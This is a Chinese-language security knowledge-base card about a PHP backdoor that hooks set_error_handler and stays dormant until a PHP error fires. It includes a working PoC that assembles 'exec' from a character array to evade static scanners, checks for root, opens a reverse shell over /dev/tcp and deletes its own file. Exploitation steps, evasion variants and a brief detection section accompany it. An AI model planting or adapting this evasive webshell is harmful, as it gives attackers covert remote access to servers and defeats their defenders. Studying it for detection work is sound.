---
id: web-php-rce-error-handler-triggered-one-shot-backdoor
title: PHP 错误触发型无交互后门：set_error_handler('evil') 注册回调，PHP 报错时才用字符数组拼出的 exec 判断 root 后反弹 shell 并 rm -rf __FILE__ 自删
type: scenario
domain: web
path: web/php/rce
technique: php-set-error-handler-triggered-one-shot-backdoor
tags:
- php
- webshell
- backdoor
- error-handler
- evasion
- self-delete
- trigger
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1519
  verified_at: '2026-12-22T09:23:09+08:00'
  notes: 已对照原文核对：set_error_handler 注册 evil 回调，回调内字符数组拼 exec、whoami 为 root 时反弹 shell 并 rm -rf __FILE__ 自删，与原文 shell-5 代码一致；无交互无请求参数，原文称无事件时 WAF 无法识别；本地无图（外链未本地化）；未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-error-handler-triggered-one-shot-backdoor/
draft: false
kb_aliases:
- set_error_handler 后门
- 错误处理触发 webshell
- 报错触发命令执行
- 无交互单次后门
- 自删后门脚本
---

## 一句话结论

把后门挂在 PHP 错误处理回调上：`set_error_handler('evil')` 注册回调，只有 PHP 运行时真的出错才进入回调执行固定命令——没有请求参数、没有交互、只跑一次；原文样例在回调里用字符数组拼出 `exec`、判断 `whoami` 为 root 后反弹 shell 并 `rm -rf __FILE__` 自删，属于“等待出错才执行、无输入无交互”的针对性脚本。

## 原理

- `set_error_handler(callable)` 把自定义函数注册为 PHP 错误处理器：任何触发 PHP 错误（notice/warning 等）的地方都会调用它。后门把危险逻辑放进这个回调，页面正常访问时不执行任何命令（没有 `$_GET`/`$_POST` 这类入口），静态分析看不到“请求参数 → 危险函数”的典型 source-sink 结构。
- 回调里再用字符数组循环拼接出 `exec`（`$arr = array('e','x','e','c'); for(...) $func .= $arr[$i];`），源码不出现 `exec` 字面量（同文实测 array 拼接对静态查杀绕过有效）。
- 触发后才执行：`if($func('whoami') === 'root')` 只在 root 环境才行动；`$func('bash -i >& /dev/tcp/0.0.0.0/8080 0>&1 | rm -rf ' . __FILE__)` 反弹 shell 并删除自身文件——单次、无交互、事后无痕。
- 为什么难查：静态查杀看“文件里有什么特征”，该脚本平时什么都不做，只有“发生错误事件”才进入回调。原文评价：没有事件时 WAF 无法识别这种强针对性脚本。
- 变体思路：触发条件可换成任意一次性事件（错误、shutdown 等）；连接方式可换成其它端口 / httpReverse 以绕 IPS 对端口的 hook（原文提到）。
- 原文语境：文章把 WebShell 分为大马 / 小马 / 脚本三类，“脚本”指无交互、固定行为、强针对性的执行脚本；该样例属于此类，是作者对“WAF 对脚本类恶意文件无能为力”的说明。

## 触发条件

- 目标 PHP 站点存在（或被写入）该脚本，且脚本被 Web 访问/包含执行；PHP 执行过程中出现一个错误触发 error handler。
- `exec` 未被 `disable_functions` 禁用（或可绕过）；回连网络可达。
- 防护以静态特征扫描为主。

## 利用步骤

1. 构造带 `set_error_handler('evil')` 的 PHP 文件，回调内用字符数组拼出 `exec`。
2. 文件放到可访问位置，访问触发一次 PHP 错误（如未定义变量 notice）。
3. 回调执行 `whoami` 判断 root，满足则反弹 shell 并删除自身。

## PoC

```php
<?php
function evil(){
    $arr = array('e','x','e','c');
    $func = '';
    for ($i=0; $i<count($arr); $i++) {
        $func = $func . $arr[$i];
    };
    if($func('whoami') === 'root'){
        $func('bash -i >& /dev/tcp/0.0.0.0/8080 0>&1 | rm -rf ' . __FILE__);
    };
};
set_error_handler('evil');
?>
```

（原文 shell-5 样例，用来测试静态查杀；原文称 array 拼接声明新 function 对静态绕过非常有效，截图是外链未本地化。）

## 变体与关联

- 同文主卡：`web-php-rce-webshell-array-char-concat-function-name-bypass`（array 字符数组循环拼接函数名，含 shell-4 的 assert/include 版本）。
- 错误处理相关：KB 中其它 set_error_handler 卡多与 PHP UAF/内存破坏利用相关（如 `web-php-rce-concat-array-error-handler-uaf-fake-closure-zif-system`），与本卡“后门触发方式”不同。
- 边界：原文对 shell-5 给出三张外链截图（未本地化，无法 Read 复核），正文结论为 array 拼接声明新 function 对静态绕过非常有效；“WAF 无法识别”是作者观点，属定性描述。

## 检测与防御

- **静态**：把 `set_error_handler` / `register_shutdown_function` / `set_exception_handler` 的回调函数体纳入扫描，检查其中是否有 `exec/system/shell_exec`、反弹 shell 与 `__FILE__` 自删。
- **动态**：监控 PHP 进程的异常外联（`/dev/tcp` 反弹 shell）与 `unlink(__FILE__)` 类自删行为；RASP 对 exec 类 sink 做运行时拦截。
- **加固**：`disable_functions` 禁用 exec 系函数；限制出站访问。
